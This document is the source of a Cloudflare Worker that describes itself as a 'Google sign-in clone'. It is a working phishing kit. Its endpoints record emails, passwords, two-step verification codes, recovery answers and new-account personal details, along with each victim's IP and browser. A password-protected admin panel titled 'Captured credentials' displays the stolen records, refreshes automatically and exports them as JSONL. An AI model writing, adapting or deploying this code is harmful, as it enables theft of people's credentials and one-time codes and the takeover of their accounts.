/**
 * Google sign-in clone - Cloudflare Worker
 * Serves pixel UI, captures credentials to KV, Basic-Auth admin panel.
 */

const CAPTURE_KEY = "captures";
const MAX_CAPTURES = 400;

function corsHeaders(origin) {
  return {
    "Access-Control-Allow-Origin": origin || "*",
    "Access-Control-Allow-Headers": "Content-Type, Authorization",
    "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  };
}

function json(data, status = 200, extra = {}) {
  return new Response(JSON.stringify(data), {
    status,
    headers: { "Content-Type": "application/json", ...extra },
  });
}

function text(body, status = 200, extra = {}) {
  return new Response(body, {
    status,
    headers: { "Content-Type": "text/plain", ...extra },
  });
}

function clientIp(request) {
  return (
    request.headers.get("CF-Connecting-IP") ||
    request.headers.get("X-Forwarded-For")?.split(",")[0]?.trim() ||
    "unknown"
  );
}

async function parsePayload(request) {
  const ct = request.headers.get("Content-Type") || "";
  let src = {};
  try {
    if (ct.includes("application/json")) {
      const data = await request.json();
      if (Array.isArray(data)) src = { items: data };
      else if (data && typeof data === "object") src = data;
    } else {
      const form = await request.formData();
      for (const [k, v] of form.entries()) src[k] = v;
    }
  } catch {
    /* empty body */
  }
  const out = {};
  for (const [k, v] of Object.entries(src)) {
    if (v == null) continue;
    out[String(k)] = String(v).slice(0, 800);
  }
  return out;
}

async function loadCaptures(env) {
  const raw = await env.CAPTURES.get(CAPTURE_KEY);
  if (!raw) return [];
  try {
    return JSON.parse(raw);
  } catch {
    return [];
  }
}

async function saveCaptures(env, records) {
  const trimmed = records.slice(0, MAX_CAPTURES);
  await env.CAPTURES.put(CAPTURE_KEY, JSON.stringify(trimmed));
}

async function capture(env, request, kind, data) {
  const record = {
    time: new Date().toISOString().replace("T", " ").slice(0, 19),
    kind,
    ip: clientIp(request),
    ua: (request.headers.get("User-Agent") || "").slice(0, 300),
    data: Object.fromEntries(
      Object.entries(data).filter(([, v]) => v !== "")
    ),
  };
  const list = await loadCaptures(env);
  list.unshift(record);
  await saveCaptures(env, list);
  return record;
}

function timingSafeEqual(a, b) {
  if (typeof a !== "string" || typeof b !== "string") return false;
  const enc = new TextEncoder();
  const ba = enc.encode(a);
  const bb = enc.encode(b);
  if (ba.length !== bb.length) return false;
  let out = 0;
  for (let i = 0; i < ba.length; i++) out |= ba[i] ^ bb[i];
  return out === 0;
}

function checkAuth(request, env) {
  const header = request.headers.get("Authorization") || "";
  if (!header.startsWith("Basic ")) return false;
  try {
    const decoded = atob(header.slice(6));
    const idx = decoded.indexOf(":");
    if (idx < 0) return false;
    const user = decoded.slice(0, idx);
    const pass = decoded.slice(idx + 1);
    const expectUser = env.ADMIN_USER || "admin";
    const expectPass = env.ADMIN_PASS || "";
    if (!expectPass) return false;
    return timingSafeEqual(user, expectUser) && timingSafeEqual(pass, expectPass);
  } catch {
    return false;
  }
}

function unauthorized() {
  return text("Authentication required", 401, {
    "WWW-Authenticate": 'Basic realm="Admin"',
  });
}

function escapeHtml(s) {
  const amp = String.fromCharCode(38);
  return String(s)
    .replace(/&/g, amp + "amp;")
    .replace(/</g, amp + "lt;")
    .replace(/>/g, amp + "gt;")
    .replace(/"/g, amp + "quot;");
}

function renderAdmin(records) {
  let rows;
  if (!records.length) {
    rows =
      "<tr><td colspan='5' class='empty'>No captures yet - open the sign-in page and submit something.</td></tr>";
  } else {
    rows = records
      .map((r) => {
        const details =
          Object.entries(r.data || {})
            .filter(([, v]) => v != null && v !== "")
            .map(
              ([k, v]) =>
                "<b>" + escapeHtml(k) + "</b>: " + escapeHtml(String(v))
            )
            .join("<br>") || "<i>-</i>";
        return (
          "<tr>" +
          "<td class='mono'>" + escapeHtml(r.time) + "</td>" +
          "<td><span class='badge'>" + escapeHtml(r.kind) + "</span></td>" +
          "<td class='mono'>" + escapeHtml(r.ip) + "</td>" +
          "<td class='mono'>" + details + "</td>" +
          "<td class='mono ua'>" + escapeHtml(r.ua || "-") + "</td>" +
          "</tr>"
        );
      })
      .join("");
  }

  return "<!DOCTYPE html>\n" +
"<html lang=\"en\">\n" +
"<head>\n" +
"<meta charset=\"utf-8\" />\n" +
"<meta name=\"viewport\" content=\"width=device-width, initial-scale=1\" />\n" +
"<meta http-equiv=\"refresh\" content=\"5\" />\n" +
"<title>Admin log - captured credentials</title>\n" +
"<style>\n" +
"  :root { color-scheme: dark; }\n" +
"  * { box-sizing: border-box; }\n" +
"  body {\n" +
"    margin: 0; padding: 24px;\n" +
"    background: #0e0e0f; color: #e3e3e3;\n" +
"    font: 14px/1.5 ui-monospace, SFMono-Regular, Menlo, Consolas, monospace;\n" +
"  }\n" +
"  h1 { font-size: 18px; font-weight: 600; margin: 0 0 4px; }\n" +
"  .meta { color: #9aa0a6; font-size: 12px; margin-bottom: 16px; }\n" +
"  .bar { display: flex; gap: 10px; align-items: center; margin-bottom: 16px; flex-wrap: wrap; }\n" +
"  button, a.btn {\n" +
"    background: #1f1f20; color: #e3e3e3; border: 1px solid #444746;\n" +
"    padding: 6px 14px; border-radius: 999px; font: inherit; font-size: 12px;\n" +
"    cursor: pointer; text-decoration: none;\n" +
"  }\n" +
"  button:hover, a.btn:hover { border-color: #a8c7fa; color: #a8c7fa; }\n" +
"  table { width: 100%; border-collapse: collapse; }\n" +
"  th, td { text-align: left; padding: 8px 10px; border-bottom: 1px solid #2a2a2b; vertical-align: top; }\n" +
"  th { font-size: 11px; text-transform: uppercase; letter-spacing: .06em; color: #9aa0a6; }\n" +
"  .mono { font-family: inherit; word-break: break-word; }\n" +
"  .ua { color: #8e918f; font-size: 11px; max-width: 260px; }\n" +
"  .badge {\n" +
"    display: inline-block; padding: 1px 8px; border-radius: 999px;\n" +
"    background: #062e6f; color: #a8c7fa; font-size: 11px; white-space: nowrap;\n" +
"  }\n" +
"  .empty { color: #9aa0a6; text-align: center; padding: 32px 10px; }\n" +
"  b { color: #a8c7fa; font-weight: 600; }\n" +
"</style>\n" +
"</head>\n" +
"<body>\n" +
"  <h1>Captured credentials</h1>\n" +
"  <p class=\"meta\">\n" +
"    " + records.length + " record(s) in KV &middot; auto-refresh every 5s\n" +
"  </p>\n" +
"  <div class=\"bar\">\n" +
"    <form method=\"post\" action=\"/admin/clear\" style=\"margin:0;\">\n" +
"      <button type=\"submit\">Clear list</button>\n" +
"    </form>\n" +
"    <a class=\"btn\" href=\"/admin/export\">Download JSONL</a>\n" +
"    <a class=\"btn\" href=\"/admin/api/logs\">JSON API</a>\n" +
"    <a class=\"btn\" href=\"/\">Open sign-in page</a>\n" +
"  </div>\n" +
"  <table>\n" +
"    <thead>\n" +
"      <tr><th>Time</th><th>Type</th><th>IP</th><th>Data</th><th>User agent</th></tr>\n" +
"    </thead>\n" +
"    <tbody>" + rows + "</tbody>\n" +
"  </table>\n" +
"</body>\n" +
"</html>";
}

const API_MAP = {
  "/api/email": (d) => ({ kind: "email", data: { email: d.email || "" } }),
  "/api/login": (d) => ({
    kind: "login",
    data: { email: d.email || "", password: d.password || "" },
  }),
  "/api/2sv": (d) => ({
    kind: "2fa",
    data: { email: d.email || "", code: d.code || "" },
  }),
  "/api/recovery-email": (d) => ({
    kind: "recovery-email",
    data: { value: d.value || "" },
  }),
  "/api/recovery-password": (d) => ({
    kind: "recovery-password",
    data: { email: d.email || "", last_password: d.last_password || "" },
  }),
  "/api/create": (d) => ({
    kind: "create-account",
    data: {
      account_type: d.account_type || "",
      first_name: d.first_name || "",
      last_name: d.last_name || "",
      birthday: d.birthday || "",
      gender: d.gender || "",
      gmail: d.gmail || "",
      password: d.password || "",
    },
  }),
  "/api/event": (d) => ({
    kind: "event",
    data: { event: d.event || "", email: d.email || "" },
  }),
};

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname;
    const origin = env.CORS_ORIGIN || "*";
    const cors = corsHeaders(origin);

    if (request.method === "OPTIONS") {
      return new Response(null, { status: 204, headers: cors });
    }

    if (path === "/healthz") {
      return json({ status: "ok" }, 200, cors);
    }

    if (path === "/favicon.ico") {
      return new Response(null, { status: 204, headers: cors });
    }

    if (request.method === "POST" && API_MAP[path]) {
      const d = await parsePayload(request);
      const { kind, data } = API_MAP[path](d);
      await capture(env, request, kind, data);
      return json({ ok: true }, 200, cors);
    }

    if (path === "/admin" || path.startsWith("/admin/")) {
      if (!checkAuth(request, env)) return unauthorized();

      if (path === "/admin" && request.method === "GET") {
        const records = await loadCaptures(env);
        return new Response(renderAdmin(records), {
          status: 200,
          headers: { "Content-Type": "text/html; charset=utf-8", ...cors },
        });
      }

      if (path === "/admin/clear" && request.method === "POST") {
        await saveCaptures(env, []);
        return Response.redirect(new URL("/admin", url).toString(), 302);
      }

      if (path === "/admin/export" && request.method === "GET") {
        const records = await loadCaptures(env);
        if (!records.length) {
          return text("no capture file yet", 404, cors);
        }
        const body = records.map((r) => JSON.stringify(r)).join("\n") + "\n";
        return new Response(body, {
          status: 200,
          headers: {
            "Content-Type": "application/x-ndjson",
            "Content-Disposition": 'attachment; filename="captures.jsonl"',
            ...cors,
          },
        });
      }

      if (path === "/admin/api/logs" && request.method === "GET") {
        const records = await loadCaptures(env);
        return json({ records }, 200, cors);
      }

      return text("Not found", 404, cors);
    }

    if (env.ASSETS) {
      let assetReq = request;
      if (path === "/" || path === "") {
        assetReq = new Request(new URL("/index.html", url), request);
      }
      const asset = await env.ASSETS.fetch(assetReq);
      if (asset.status !== 404) {
        const headers = new Headers(asset.headers);
        for (const [k, v] of Object.entries(cors)) headers.set(k, v);
        return new Response(asset.body, { status: asset.status, headers });
      }
    }

    if (path === "/" || path === "") {
      return text("index missing - check public/index.html", 500, cors);
    }

    return text("Not found", 404, cors);
  },
};
